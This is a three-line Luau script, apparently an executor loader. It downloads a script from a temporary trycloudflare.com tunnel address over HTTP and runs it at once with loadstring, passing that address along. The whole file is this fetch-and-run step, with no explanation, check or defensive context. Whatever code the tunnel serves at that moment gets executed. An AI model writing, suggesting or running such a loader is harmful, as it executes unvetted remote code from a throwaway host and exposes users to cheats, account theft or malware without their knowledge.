local BridgeURL = "dinner-offered-erp-joan.trycloudflare.com"
local source = request({ Url = "https://" .. BridgeURL .. "/script.luau", Method = "GET" }).Body
loadstring(source)({ BridgeURL = BridgeURL })
